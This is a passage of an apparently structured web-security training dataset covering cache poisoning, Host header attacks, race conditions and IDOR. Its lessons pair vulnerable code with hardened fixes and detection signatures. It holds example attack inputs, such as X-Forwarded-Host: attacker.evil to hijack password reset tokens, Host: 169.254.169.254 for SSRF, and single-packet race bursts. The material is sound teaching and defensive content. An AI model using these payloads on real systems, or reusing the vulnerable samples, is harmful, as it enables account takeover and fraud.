          "Neutralizes unkeyed header reflection at ingress and confines public caching to canonical /static/ paths rather than global extension rules.",
      },
      walkthrough: [
        "First, probe with a benign cache buster (?cb=test123) and X-Forwarded-Host: attacker.evil so only the isolated test key is modified.",
        "Confirm X-Cache: miss turns to X-Cache: hit on the second request and that attacker.evil appears in the rendered HTML.",
        "For remediation, strip or overwrite client-supplied X-Forwarded-Host at the edge, use relative URLs ('/assets/app.js') on the origin, and enforce prefix-based caching rather than extension-based caching.",
        "Retest after the change: the same request with `?cb=test124` and the forged header now renders the real host, and an authenticated `GET /account/x.css` returns `Cache-Control: no-store, private` with `X-Cache: MISS` on every repeat.",
      ],
    },
    caveats: [
      {
        title: "Always Use a Cache Buster During Poisoning Tests",
        detail:
          "Testing without a unique query string or header can poison the live homepage for thousands of real users and trigger an incident.",
        example:
          "Sending a test header to `/` without `?cb=unique` can lock a broken response in CDN edge nodes for the entire `max-age` window.",
      },
      {
        title: "Vary Header Can Cause Cache DoS or Fail Open",
        detail:
          "Adding Vary: User-Agent fragments cache hit ratios, while Vary: X-Forwarded-Host is still dangerous if the origin reflects headers inconsistently across proxies.",
        example:
          "Setting `Vary: User-Agent` creates thousands of cache variants per URL, collapsing hit rates and driving traffic back to the origin.",
      },
      {
        title: "Cache Deception Requires Unauthenticated Retrieval",
        detail:
          "In a deception test, confirm that a second unauthenticated request (without cookies) retrieves the victim's private body via X-Cache: hit.",
        example:
          "Seeing `X-Cache: MISS` on the authenticated request is only step one; deception is confirmed only when a cookie-free `curl` gets `X-Cache: HIT` with private fields.",
      },
    ],
    edgeCases: [
      {
        title: "Cache Key Normalization Mismatch (Trailing Slash / Case / Encoded Delimiters)",
        scenario:
          "The CDN treats `/account%2fprofile.css` as a cacheable `.css` file and normalizes `%2f` only after caching, whereas the origin decodes `%2f` before routing and serves `/account/profile` with user PII.",
        mitigation:
          "Perform URL decoding and dot-segment normalization once at the edge before both cache-key calculation and upstream forwarding, and enforce `Cache-Control: no-store` on `/account/*`.",
        example:
          "Requesting `/account%2f..%2fstatic/a.css` can match a CDN `/static/` cache rule before the origin resolves it back to `/account`.",
      },
      {
        title: "Rack / Bottle Semicolon Parameter Cloaking",
        scenario:
          "An attacker requests `/home?utm_source=1;callback=alert(1)` where the CDN strips `utm_source` as a single unkeyed parameter up to `&`, while the backend splits query parameters on both `&` and `;`.",
        mitigation:
          "Disable semicolon query splitting in backend frameworks and avoid excluding arbitrary query parameters from CDN cache keys.",
        example:
          "A CDN drops `utm_source=1;lang=fr` as one marketing key, while a semicolon-splitting origin reads `lang=fr` and caches the wrong locale.",
      },
      {
        title: "Cache-Poisoned Denial of Service (CPDoS)",
        scenario:
          "An unkeyed header makes the origin fail: an oversized header (HHO), a bad control character (HMC), or `X-HTTP-Method-Override: DELETE` (HMO). The origin returns 400 or 404, and a CDN that caches error responses serves that error to every visitor of the URL.",
        mitigation:
          "Do not cache 4xx and 5xx responses, or cap them at a few seconds. Align header size limits between CDN and origin, and strip method-override headers at the edge.",
        example:
          "Sending an unkeyed 12 KB header triggers an origin `400 Bad Request` that a misconfigured CDN caches and serves to all visitors of `/home`.",
      },
    ],
    detection: [
      {
        source: "CDN / edge cache logs",
        signal:
          "Responses served as cache HIT for paths under `/account`, `/api` or `/profile`, or any HIT on a response that originally set `Set-Cookie` or `Cache-Control: private`. Any such HIT is a deception or misconfiguration incident.",
        example:
          "`cache_status=HIT uri=/account/x.css status=200 origin_cc=private severity=critical` flags cached private data immediately.",
      },
      {
        source: "WAF / reverse proxy request logs",
        signal:
          "Requests that carry `X-Forwarded-Host`, `X-Host`, `X-Original-URL`, `X-Rewrite-URL` or `X-Forwarded-Scheme` from the internet, and bursts of random cache-buster parameters from one client (Param Miner pattern). False positive: corporate proxies that add `X-Forwarded-*`.",
        example:
          "`src=203.0.113.44 uri=/home?cb=9f2a hdr_xfh=probe.example distinct_cb_1m=45` matches automated unkeyed-header probing.",
      },
      {
        source: "Synthetic monitoring",
        signal:
          "A canary fetches key cached pages without cookies every minute and diffs script `src` hosts, canonical links and redirect targets against an allowlist. A foreign host in cached HTML means the cache is already poisoned. Purge and alert.",
        example:
          "`canary=home_html unexpected_script_host=untrusted.example expected=app.example action=purge_and_page` detects live cache poisoning.",
      },
      {
        source: "CDN error-rate metrics",
        signal:
          "A sudden rise in cached 400 or 404 responses for a normally healthy URL. This is the CPDoS signature. False positive: a real broken deploy, so check origin error rate too.",
        example:
          "`uri=/ cache_status=HIT status=400 rate=94% origin_400_rate=0%` confirms a cached error page causing CPDoS.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger Web Cache Poisoning and Web Cache Deception labs (unkeyed headers, parameter cloaking, fat GET, and delimiter-based cache deception).",
      tools: ["Burp Suite Param Miner", "curl", "Nginx / Varnish"],
      verificationSteps: [
        "Run Param Miner 'Guess headers' with a cache-buster parameter on a cached endpoint to uncover unkeyed reflection.",
        "Send an authenticated request to '/profile/nonexistent.css' and then fetch the identical URL unauthenticated; confirm it does not return X-Cache: hit with private data.",
        "Verify dynamic endpoints emit 'Cache-Control: no-store, private' regardless of trailing extensions or matrix semicolons.",
        "In a local Docker lab with the hardened Nginx config, repeat the poisoning request with `X-Forwarded-Host: attacker.example` and confirm the origin receives `X-Forwarded-Host: app.example` in its logs.",
      ],
    },
    relatedIds: [6, 20, 22, 30],
  },
  {
    id: 22,
    slug: "22-http-host-header-attacks",
    stageId: 1,
    title: "HTTP Host Header Attacks",
    type: "Offensive",
    difficulty: "Intermediate",
    summary:
      "Changing the Host header to poison password reset links, bypass host-based access controls, or route requests to internal systems.",
    mentalModel:
      "Many websites share one IP address through virtual hosting, so the HTTP Host header tells the server which site received the request. Some applications read this header and use it to build password reset links, redirect URLs, or internal routes. If they treat the header as trusted, an attacker can put their own domain in it. At the infrastructure level, a load balancer and an origin server can parse the Host differently. That gap lets an attacker reach internal-only systems through routing-based SSRF (server-side request forgery).",
    instantExamples: {
      small:
        "Sending `Host: attacker.example` to `/forgot-password` causes a naive handler using `req.hostname` to email a reset link pointing to `attacker.example`.",
      tricky:
        "Even when the edge validates an absolute request line like `GET https://app.example/reset`, a conflicting `Host: evil.example` header can still reach backend link builders.",
    },
    standards: [
      "OWASP Top 10:2025 A02 Security Misconfiguration",
      "OWASP ASVS 5.0 V13 Configuration",
      "CWE-640 Weak Password Recovery Mechanism for Forgotten Password",
      "CWE-918 Server-Side Request Forgery (routing-based SSRF)",
      "CWE-20 Improper Input Validation",
    ],
    subtopics: [
      {
        title: "Password Reset Poisoning",
        explanation:
          "When a forgot-password handler builds 'https://' + req.headers.host + '/reset?token=' + token, an attacker submits the victim's email with Host: attacker.evil. When the victim clicks the emailed link, their secret reset token is sent directly to the attacker's server.",
        keyMechanism:
          "Application generates absolute security-sensitive links from the incoming Host or X-Forwarded-Host header instead of a static configured canonical origin.",
        example:
          "Replacing `https://${req.hostname}/reset` with `new URL('/reset', CANONICAL_ORIGIN)` ensures emailed tokens never embed a client-supplied host.",
      },
      {
        title: "Virtual Host & Host-Based Access Control Bypass",
        explanation:
          "Internal admin panels or 'localhost'-only health checks often trust Host: localhost or Host: 127.0.0.1 instead of real authentication. Sending a request to the public TLS endpoint with a forged internal Host header bypasses naive perimeter checks.",
        keyMechanism:
          "Virtual host routing trusts the Host header while edge proxies forward arbitrary Host values unless pinned.",
        example:
          "Sending `Host: localhost` over a public HTTPS connection reaches a misconfigured local-only route if the check inspects the header instead of peer identity.",
      },
      {
        title: "Ambiguous Host Headers & Absolute-Form URI Discrepancies",
        explanation:
          "Sending two Host headers (Host: legitimate.com followed by Host: evil.com) or an HTTP/1.1 absolute-form request line ('GET https://legitimate.com/reset HTTP/1.1' paired with 'Host: evil.com') splits front-end routing from back-end link generation.",
        keyMechanism:
          "Front-end routes using the request-line URL or first Host header, while backend frameworks read the second Host header.",
        example:
          "In Node.js, `req.headers.host` keeps only the first `Host` header, so middleware must count occurrences in `req.rawHeaders` to reject duplicates.",
      },
      {
        title: "Routing-Based SSRF via Host Manipulation",
        explanation:
          "Reverse proxies configured with dynamic proxy_pass rules or DNS lookups on the Host header can be coerced into connecting to internal RFC 1918 IP addresses or cloud metadata endpoints when Host: 169.254.169.254 is supplied.",
        keyMechanism:
          "Bind virtual hosts explicitly with a strict default-deny catch-all server block and validate Host against a static domain allowlist.",
        example:
          "Replacing dynamic `proxy_pass http://$http_host;` with a static upstream map and a `default_server` reject block closes internal host routing.",
      },
    ],
    practicalExample: {
      title: "Password Reset Host Header Poisoning and Canonical Base URL Enforcement",
      scenario:
        "An authentication service generates password reset emails using Express req.get('host'), allowing an attacker to hijack reset tokens.",
      vulnerableOrAttack: {
        language: "javascript",
        filename: "reset-vulnerable.js",
        code: `import express from "express";
const app = express();
app.set("trust proxy", true); // trusts X-Forwarded-* from ANY client

app.post("/forgot-password", async (req, res) => {
  const { email } = req.body;
  const token = await issueResetToken(email);

  // Vulnerable: with trust proxy on, req.hostname returns the client-sent X-Forwarded-Host
  const resetUrl = \`https://\${req.hostname}/reset?token=\${token}\`;
  await sendEmail(email, \`Reset your password: \${resetUrl}\`);
  res.json({ ok: true });
});

// Attack request:
// POST /forgot-password HTTP/1.1
// Host: victim.example
// X-Forwarded-Host: attacker.evil`,
        annotation:
          "With Express 'trust proxy' set to true, req.hostname reads X-Forwarded-Host verbatim from any client, so the victim's reset token is emailed inside a link to attacker.evil. Without trust proxy the same flaw appears when code reads the Host header directly.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "reset-hardened.ts",
        code: `import express from "express";

const app = express();
const ALLOWED_HOSTS = new Set(["app.example.com", "www.example.com"]);
const CANONICAL_ORIGIN = "https://app.example.com";

// 1. Reject unrecognized or duplicate Host headers (trust proxy stays off)
app.use((req, res, next) => {
  // Node keeps only the first Host header in req.headers, so count duplicates in rawHeaders
  const hostCount = req.rawHeaders.filter((name, i) => i % 2 === 0 && name.toLowerCase() === "host").length;
  const rawHost = (req.headers.host ?? "").toLowerCase().replace(/:443$/, "");
  if (hostCount !== 1 || !ALLOWED_HOSTS.has(rawHost)) {
    return res.status(400).json({ error: "Invalid Host header" });
  }
  next();
});

app.post("/forgot-password", async (req, res) => {
  const { email } = req.body;
  const token = await issueResetToken(email);

  // 2. Construct security links strictly from server-configured canonical origin
  const resetUrl = new URL("/reset", CANONICAL_ORIGIN);
  resetUrl.searchParams.set("token", token);
  await sendEmail(email, \`Reset your password: \${resetUrl.toString()}\`);
  res.json({ ok: true });
});`,
        annotation:
          "Enforces an exact Host allowlist with port normalization, detects duplicate Host headers through rawHeaders (req.headers silently keeps only the first), leaves trust proxy off, and builds reset URLs only from a static CANONICAL_ORIGIN.",
      },
      walkthrough: [
        "In reset-vulnerable.js, an attacker sends victim@example.com in the POST body with 'X-Forwarded-Host: attacker.evil' (or a forged Host header).",
        "Express returns attacker.evil from req.hostname, emailing a link pointing to https://attacker.evil/reset?token=... directly to the victim.",
        "In reset-hardened.ts, middleware rejects unknown or duplicate Host headers with 400, and the email builder uses CANONICAL_ORIGIN rather than any request header.",
        "Even if the victim never clicks, mail scanners and link previewers may fetch the poisoned link. So also make reset tokens single-use, short-lived (15 to 30 minutes), and invalidate them when a new reset is requested.",
      ],
    },
    caveats: [
      {
        title: "Express trust proxy Enables X-Forwarded-Host Spoofing",
        detail:
          "Setting app.set('trust proxy', true) makes Express req.hostname (and req.host in Express 5) trust the client-supplied X-Forwarded-Host. Set trust proxy to the exact hop count or proxy IPs, and make the edge proxy overwrite X-Forwarded-Host unconditionally.",
        example:
          "With `app.set('trust proxy', true)`, a direct request carrying `X-Forwarded-Host: evil.example` overrides `req.hostname` even when `Host` is valid.",
      },
      {
        title: "Prefix, Suffix and Port Checks Are Easy to Get Wrong",
        detail:
          "`host.startsWith('app.example.com')` accepts `app.example.com.attacker.evil`, and `host.endsWith('example.com')` accepts `evilexample.com`. The Host value may also include a port (`app.example.com:443` or `app.example.com:1@evil`). Parse the port off, lowercase, and compare with exact set membership.",
        example:
          "`'app.example.com.evil.test'.startsWith('app.example.com')` returns `true`, whereas `ALLOWED_HOSTS.has(normalizedHost)` rejects it.",
      },
      {
        title: "Framework Helpers Silently Read the Host Header",
        detail:
          "Django `request.build_absolute_uri()`, Rails `url_for`, Laravel `url()` and Spring `ServletUriComponentsBuilder.fromCurrentRequest()` all derive the origin from the request. Configure `ALLOWED_HOSTS` (Django), `config.hosts` (Rails 6+), or a fixed base URL, and audit every email template that builds absolute links.",
        example:
          "Leaving Django `ALLOWED_HOSTS = ['*']` lets `request.build_absolute_uri('/reset')` emit links using whatever `Host` arrived on the wire.",
      },
    ],
    edgeCases: [
      {
        title: "Duplicate Host Headers & Absolute-Form URI Split",
        scenario:
          "A front-end CDN validates the request line 'GET https://app.example.com/forgot HTTP/1.1' and forwards a second 'Host: evil.com' header that the origin framework uses for URL generation.",
        mitigation:
          "Configure the edge proxy to reject requests containing multiple Host headers or mismatched request-target authorities, and hardcode CANONICAL_ORIGIN in backend config.",
        example:
          "Sending `GET https://app.example.com/forgot HTTP/1.1` with `Host: evil.example` tests whether edge and origin enforce authority parity.",
      },
      {
        title: "Nginx Catch-All Default Server Block",
        scenario:
          "An Nginx virtual host defines 'server_name app.example.com' without an explicit catch-all 'default_server' block, causing requests with Host: evil.com to fall through to the first configured site.",
        mitigation:
          "Add an explicit 'listen 443 ssl default_server; return 444;' block in Nginx so unrecognized Host headers are dropped before reaching applications.",
        example:
          "Without a `default_server` block returning `444`, sending `Host: unknown.example` to Nginx falls through to the first `server` stanza.",
      },
      {
        title: "Connection-State Routing Attacks",
        scenario:
          "Some proxies validate the Host header only on the first request of a keep-alive connection and then reuse the routing decision. The attacker sends a valid first request, then a second request on the same connection with `Host: 192.168.0.1` to reach an internal back-end.",
        mitigation:
          "Validate Host on every request, not per connection, and route by an explicit static server_name map. Test with Burp Repeater 'Send group in sequence (single connection)'.",
        example:
          "Sending request 1 with `Host: app.example.com` followed by request 2 with `Host: internal.local` on one keep-alive socket reveals connection-level host caching.",
      },
    ],
    detection: [
      {
        source: "Edge proxy / load balancer access logs",
        signal:
          "Requests whose Host is not in the served domain list, Host values that are IPs, `localhost` or RFC 1918 ranges, duplicate Host headers, or absolute-form request lines whose authority differs from Host. Nginx `return 444` hits on the default server are a good counter. False positive: internet-wide scanners hitting the bare IP.",
        example:
          "`vhost=_default status=444 host=\"169.254.169.254\" src=198.51.100.22` catches unrecognized internal Host probes at Nginx ingress.",
      },
      {
        source: "Application logs",
        signal:
          "400 `Invalid Host header` rejects from the middleware, and any request to `/forgot-password` that carries `X-Forwarded-Host`, `X-Host` or `Forwarded: host=`. Alert when one client triggers resets for several different accounts.",
        example:
          "`route=/forgot-password status=400 reason=\"Invalid Host header\" x_forwarded_host=\"probe.example\"` logs a blocked reset-poisoning attempt.",
      },
      {
        source: "Email / auth service telemetry",
        signal:
          "Password reset emails whose link host differs from the canonical origin (check at send time), and reset tokens redeemed from an IP or ASN different from the requester shortly after send. Either means links were poisoned or intercepted.",
        example:
          "`mailer=reset_link blocked=true parsed_host=untrusted.example expected_host=app.example.com` stops poisoned emails before SMTP dispatch.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger HTTP Host Header Attacks labs (password reset poisoning, web cache poisoning via dangling Host, routing-based SSRF, and host validation bypass).",
      tools: ["Burp Suite Repeater", "Burp Collaborator / interactsh", "Nginx"],
      verificationSteps: [
        "Send a password reset request with 'Host: interactsh.local' and separately with 'X-Forwarded-Host: interactsh.local' and inspect the generated email link.",
        "Test absolute-form URI ('GET https://target/ HTTP/1.1' + 'Host: evil.local') and duplicate Host headers against the edge proxy.",
        "Confirm invalid Host values receive HTTP 400/444 and reset links always resolve to the configured canonical domain.",
        "Run the vulnerable and hardened apps in local Docker containers with MailHog or Mailpit as the SMTP sink, repeat the poisoned request against both, and compare the link host in the captured emails.",
      ],
    },
    relatedIds: [13, 14, 20, 21],
  },
  {
    id: 23,
    slug: "23-race-condition-fail-closed-handling",
    stageId: 1,
    title: "Race Condition Testing & Fail-Closed Exception Handling",
    type: "Both",
    difficulty: "Advanced",
    summary:
      "Sending parallel requests to exploit a check-then-act gap, so a single-use coupon is spent twice or a withdrawal runs twice, and defending with atomic transactions, rollbacks, and fail-closed error handlers.",
    mentalModel:
      "A time-of-check to time-of-use (TOCTOU) race condition exploits the gap between reading state and writing the update. Typical checks look like balance >= amount or coupon_used == false. Twenty requests can arrive together in one burst over HTTP/2 through a single-packet attack. Then all of them pass the check before one write commits, so a one-time limit fails. Errors create a second problem: if code catches an error and continues, the system fails open. A transfer can then credit funds with no debit, or an authorization check is skipped during a timeout.",
    instantExamples: {
      small:
        "Sending 20 concurrent `POST /withdraw` calls for `$100` against a `$100` balance passes a separate `SELECT` check multiple times before any `UPDATE` commits.",
      tricky:
        "Replaying 20 requests with one `PHPSESSID=A` looks safe because PHP locks the session file, yet 10 on `PHPSESSID=A` plus 10 on `PHPSESSID=B` for the same user still race the DB row.",
    },
    standards: [
      "OWASP Top 10:2025 A10 Mishandling of Exceptional Conditions",
      "OWASP Top 10:2025 A06 Insecure Design",
      "OWASP ASVS 5.0 V2 Validation and Business Logic",
      "CWE-362 Concurrent Execution Using Shared Resource (Race Condition)",
    ],
    subtopics: [
      {
        title: "TOCTOU & Limit-Overrun Exploitation",
        explanation:
          "Classic flaws include redeeming a single-use gift card multiple times, withdrawing more than an account balance, or bypassing rate limits on MFA verification. Under sequential testing the endpoint behaves correctly, but parallel concurrency breaks the read-then-write assumption.",
        keyMechanism:
          "Exploit read-before-write gaps where two concurrent database transactions read the same initial state under READ COMMITTED isolation.",
        example:
          "Under default `READ COMMITTED`, two simultaneous transactions both read `coupon_used = false` and grant the same one-time discount twice.",
      },
      {
        title: "HTTP/2 Single-Packet Attack Technique",
        explanation:
          "Network jitter normally spreads concurrent HTTP/1.1 requests across milliseconds, missing sub-millisecond collision windows. By multiplexing 20-30 HTTP/2 streams into one TCP packet (last-byte sync / single-packet attack), all requests reach the server parser in the exact same microsecond.",
        keyMechanism:
          "Hold final DATA/HEADERS frames in Burp Repeater 'Send group in parallel (single-packet attack)' to eliminate network jitter.",
        example:
          "Withholding the final `END_STREAM` byte across 20 HTTP/2 streams and flushing them in one TCP segment via Burp `Send group in parallel (single-packet attack)` shrinks arrival jitter under 1 ms.",
      },
      {
        title: "Atomic Database Constraints & Optimistic/Pessimistic Locking",
        explanation:
          "Application-level mutexes fail across horizontally scaled pods. Correctness belongs in the database using atomic conditional updates ('UPDATE wallets SET balance = balance - $1 WHERE id = $2 AND balance >= $1'), unique constraint indexes for one-time tokens, or row-level locks ('SELECT ... FOR UPDATE').",
        keyMechanism:
          "Enforce invariants inside the storage engine using atomic conditional UPDATEs, UNIQUE constraints, or SERIALIZABLE/FOR UPDATE transactions.",
        example:
          "`UPDATE wallets SET balance = balance - $1 WHERE user_id = $2 AND balance >= $1` returns `rowCount = 0` for the 19 losing concurrent requests.",
      },
      {
        title: "Fail-Closed Exception Handling & Transactional Rollback",
        explanation:
          "If an upstream fraud check times out, a signature verifier throws an unexpected exception, or step 2 of a transfer crashes, catch blocks must abort and roll back cleanly rather than returning 'allow = true' or leaving partial state committed. Global exception handlers must also avoid leaking stack traces.",
        keyMechanism:
          "Default-deny on any exception or timeout and wrap multi-step state mutations in ACID transactions with guaranteed rollback.",
        example:
          "When `notifyExternalLedgerOrThrow()` times out, `catch` executes `ROLLBACK` so neither the wallet debit nor the idempotency row commits partially.",
      },
    ],
    practicalExample: {
      title: "Double-Spend TOCTOU vs. Atomic Conditional SQL Update and Fail-Closed Transaction",
      scenario:
        "A wallet withdrawal endpoint checks a user's balance in Node.js before deducting funds and fails open if an external ledger call throws an error.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "withdraw-vulnerable.ts",
        code: `export async function withdrawVulnerable(db: any, userId: string, amount: number) {
  // Vulnerable 1 (TOCTOU): concurrent requests read balance=100 simultaneously
  const { rows } = await db.query("SELECT balance FROM wallets WHERE user_id = $1", [userId]);
  if (rows[0].balance < amount) {
    throw new Error("Insufficient funds");
  }

  // Vulnerable 2: external audit call inside unguarded flow; fail-open catch ignores error
  try {
    await notifyExternalLedger(userId, amount);
  } catch {
    // Fails open silently on timeout!
  }

  await db.query("UPDATE wallets SET balance = balance - $1 WHERE user_id = $2", [
    amount,
    userId,
  ]);
}`,
        annotation:
          "Reads balance outside an atomic lock (allowing double-withdrawal via single-packet concurrency) and silently swallows ledger failures.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "withdraw-hardened.ts",
        code: `export async function withdrawHardened(
  pool: any,
  userId: string,
  amount: number,
  idempotencyKey: string
) {
  if (!Number.isSafeInteger(amount) || amount <= 0) {
    throw new Error("Invalid positive integer amount");
  }
  const client = await pool.connect();
  try {
    await client.query("BEGIN");

    // 1. Unique constraint prevents replay of the same operation
    await client.query(
      "INSERT INTO withdrawal_keys (user_id, key) VALUES ($1, $2)",
      [userId, idempotencyKey]
    );

    // 2. Atomic conditional update prevents negative balance even under full concurrency
    const res = await client.query(
      \`UPDATE wallets
       SET balance = balance - $1
       WHERE user_id = $2 AND balance >= $1
       RETURNING balance\`,
      [amount, userId]
    );
    if (res.rowCount !== 1) {
      throw new Error("Insufficient funds");
    }

    // 3. Fail-closed: any downstream failure rolls back the entire transaction
    await notifyExternalLedgerOrThrow(userId, amount, idempotencyKey);
    await client.query("COMMIT");
    return { balance: res.rows[0].balance };
  } catch (err) {
    await client.query("ROLLBACK");
    throw err;
  } finally {
    client.release();
  }
}`,
        annotation:
          "Combines an idempotency UNIQUE constraint, an atomic balance-checked UPDATE, and strict transaction rollback on any exception (fail-closed).",
      },
      walkthrough: [
        "In `withdrawVulnerable`, 20 parallel HTTP/2 requests all read `balance = 100` before any `UPDATE` executes, withdrawing 2000 from a 100 balance.",
        "In `withdrawHardened`, PostgreSQL acquires an exclusive row lock on the matching wallet during the single conditional `UPDATE`; concurrent queries queue behind it and observe the decremented balance.",
        "If `notifyExternalLedgerOrThrow` throws or times out, the `catch` block executes `ROLLBACK`, ensuring the wallet deduction and idempotency key never persist partially. For slow downstream APIs, persist an outbox row inside the same transaction so network latency does not hold DB locks.",
        "Verify by firing 20 single-packet requests with the same and distinct idempotency keys against a local lab, confirming exactly one withdrawal commits and injected downstream errors leave the balance untouched.",
      ],
    },
    caveats: [
      {
        title: "ORM Save Patterns Reintroduce TOCTOU",
        detail:
          "Fetching a model with `const w = await Wallet.findByPk(id)` and calling `w.balance -= 50; await w.save()` emits an unconditional `SET balance = 50`, silently overwriting concurrent updates unless optimistic version columns or atomic decrements are used.",
        example:
          "Two workers running `w.balance -= 50; await w.save()` from `100` both write `SET balance = 50`, losing one `$50` deduction silently.",
      },
      {
        title: "Multi-Endpoint Race Windows",
        detail:
          "Races also span distinct endpoints (e.g., uploading a malicious file in request A while a validation/AV scan hasn't finished in request B before execution or download).",
        example:
          "Adding a second item via `POST /cart/add` while `POST /checkout/confirm` is in flight can ship unpaid items if cart state is not locked.",
      },
      {
        title: "In-Memory Locks Fail in Multi-Instance Clusters",
        detail:
          "Using JavaScript async mutexes or Python threading.Lock only serializes requests inside one process; Kubernetes deployments with multiple pods require database locks or distributed Redlock/leases.",
        example:
          "An in-memory `Mutex` holds only inside Pod A while Pod B processes a parallel withdrawal for the same `user_id` at the same millisecond.",
      },
    ],
    edgeCases: [
      {
        title: "Session-Based Concurrency Serialization Masking Real Bugs",
        scenario:
          "PHP default file-based session locks serialize requests sharing the same PHPSESSID, making single-session race testing appear safe while parallel requests using two different sessions for the same user account still race.",
        mitigation:
          "Test race conditions using distinct authenticated sessions or bearer tokens belonging to the same account/tenant.",
        example:
          "Sending 10 parallel requests with `PHPSESSID=A` queues one-by-one, whereas 5 with `PHPSESSID=A` and 5 with `PHPSESSID=B` hit the DB concurrently.",
      },
      {
        title: "Fail-Open Authorization Middleware on Dependency Timeout",
        scenario:
          "An auth middleware queries Redis for a token revocation list inside a try/catch that logs the timeout and calls `next()` to preserve availability, letting revoked tokens succeed during Redis outages.",
        mitigation:
          "Always fail closed (HTTP 503/401) in security-critical authorization, revocation, and fraud middleware when backing stores are unreachable.",
        example:
          "When `redis.get('revoked:' + jti)` throws `ETIMEDOUT`, returning `503 Service Unavailable` stops revoked sessions from slipping through.",
      },
      {
        title: "Non-Atomic Redis Check-Then-Act on Distributed Counters",
        scenario:
          "A coupon service calls Redis `GET uses` followed by `INCR uses` in two network round trips; 20 concurrent pods read `uses = 0` simultaneously and all redeem a single-use code.",
        mitigation:
          "Execute the threshold check and increment inside a single Redis Lua script (`EVALSHA`) or use `SET key value NX EX` for atomic single-use locks.",
        example:
          "Replacing separate `GET` + `INCR` commands with `SET coupon:CODE1 1 NX EX 3600` ensures only one pod receives `OK`.",
      },
    ],
    detection: [
      {
        source: "Reverse proxy / API gateway logs",
        signal:
          "Burst of >=10 identical POST/PUT requests to value-bearing routes (withdraw, redeem, transfer) arriving within <50ms from one account or HTTP/2 connection.",
        example:
          "`route=/api/withdraw method=POST h2_conn=c991 count_50ms=20 userId=u_204` flags a single-packet concurrency burst.",
      },
      {
        source: "Database & application error logs",
        signal:
          "Spikes in unique-constraint violations (`23505` on idempotency keys), serialization failures (`40001`), deadlocks (`40P01`), or unhandled exceptions on transactional routes.",
        example:
          "`pg_code=23505 constraint=withdrawal_keys_pkey userId=u_204 count_10s=19` shows idempotency constraints catching parallel replays.",
      },
      {
        source: "Ledger reconciliation job telemetry",
        signal:
          "Scheduled invariant audit detecting negative wallet balances, duplicate coupon redemptions, or ledger debits diverging from external payout records (indicates silent fail-open drift).",
        example:
          "`job=ledger_audit invariant=non_negative_balance violations=1 wallet_id=w_88 balance=-400` catches double-spend drift after the fact.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger Race Conditions labs (limit-overrun coupon reuse, multi-endpoint cart checkout race, and single-packet email confirmation race), then test a local Docker PostgreSQL + Node wallet service.",
      tools: ["Burp Suite Repeater (Single-Packet Attack)", "Turbo Intruder", "PostgreSQL"],
      verificationSteps: [
        "Group 20 identical coupon-redeem or withdrawal requests in Burp Repeater and send with 'Send group in parallel (single-packet attack)'.",
        "Verify only 1 request succeeds (HTTP 200) while the other 19 fail cleanly (HTTP 409/400) and final balance remains exact.",
        "Simulate a downstream timeout inside the transaction and verify the database rolls back completely with zero partial writes.",
        "Repeat the parallel burst using two distinct authenticated sessions for the same user account to confirm session-level locking is not masking an underlying race.",
      ],
    },
    relatedIds: [16, 24, 26, 30],
  },
  {
    id: 24,
    slug: "24-idor-bola-bfla-enforcement",
    stageId: 1,
    title: "IDOR / BOLA (API1) & BFLA (API5) Testing & Enforcement",
    type: "Both",
    difficulty: "Foundation",
    summary:
      "Swapping object IDs or calling admin HTTP methods to reach other tenants' records or functions, and preventing this with central server-side ownership and role checks that deny by default.",
    mentalModel:
      "Authentication proves who you are. Authorization proves what records and actions you may use, and it fails in two ways. Broken object level authorization (BOLA, also called IDOR) means a user reads another tenant's record by changing its ID. Broken function level authorization (BFLA) means a normal user calls an admin action. APIs pass IDs in URLs, query parameters, JSON bodies, and GraphQL arguments. Hiding UI buttons or using hard-to-guess UUIDs does not protect them. Every data query must include the tenant and role of the authenticated principal, enforced in one central deny-by-default place.",
    instantExamples: {
      small:
        "Changing `GET /api/tickets/1042` to `GET /api/tickets/1043` returns another organization's ticket when the query filters only by `id`.",
      tricky:
        "Single-record routes can enforce `orgId` properly while a bulk `POST /api/tickets/export` or GraphQL `node(id)` resolver silently omits the tenant predicate.",
    },
    standards: [
      "OWASP Top 10:2025 A01 Broken Access Control",
      "OWASP API Security Top 10 API1:2023 Broken Object Level Authorization",
      "OWASP API Security Top 10 API5:2023 Broken Function Level Authorization",
      "CWE-639 Authorization Bypass Through User-Controlled Key",
    ],
    subtopics: [
      {
        title: "BOLA / IDOR Across Identifiers & Nested Resources",
        explanation:
          "Swapping '/api/invoices/1042' to '1043' tests horizontal privilege escalation. Even when top-level paths enforce ownership, secondary parameters like '?org_id=', GraphQL node IDs, or batch export IDs frequently omit ownership filters.",
        keyMechanism:
          "Scope every database lookup directly by both record ID AND authenticated tenant/owner ID (WHERE id = $1 AND org_id = $2).",
        example:
          "Querying `WHERE id = $1 AND org_id = $2` with `req.user.orgId` returns zero rows instead of leaking another tenant's invoice.",
      },
      {
        title: "BFLA: Hidden Admin Endpoints & HTTP Method Abuse",
        explanation:
          "Broken Function Level Authorization occurs when regular user tokens can invoke '/api/admin/users' or send 'DELETE /api/users/42' because UI hides the button or middleware only guards GET/POST while allowing PATCH/DELETE.",
        keyMechanism:
          "Enforce explicit role/capability policies on every route and HTTP verb with deny-by-default middleware.",
        example:
          "A standard user replaying `DELETE /api/users/42` succeeds when the UI hides the delete button but the route lacks `requireRole('admin')`.",
      },
      {
        title: "Systematic Cross-Account Matrix Testing",
        explanation:
          "Automated scanners struggle to understand tenant ownership semantics. Security engineers capture authenticated traffic as User A (low privilege), replay every endpoint using User B's token (same role, different tenant) and an unauthenticated session, and diff response statuses and payloads.",
        keyMechanism:
          "Use Burp Autorize or API integration test suites asserting 403/404 for cross-tenant and lower-privilege actors on every route.",
        example:
          "Replaying User A's captured `GET /api/tickets/1042` with User B's JWT flags a BOLA violation immediately if HTTP 200 returns the same JSON.",
      },
      {
        title: "Centralized Policy Enforcement & RLS Defense-in-Depth",
        explanation:
          "Scattering manual `if (record.userId !== req.user.id)` checks in every controller leads to human omission. Mature backends enforce centralized authorization decorators/PDP checks and backstop them with PostgreSQL Row-Level Security (RLS) tied to session tenant variables.",
        keyMechanism:
          "Pair centralized RBAC/ABAC policy middleware with database Row-Level Security so cross-tenant reads fail even if a query omits a WHERE clause.",
        example:
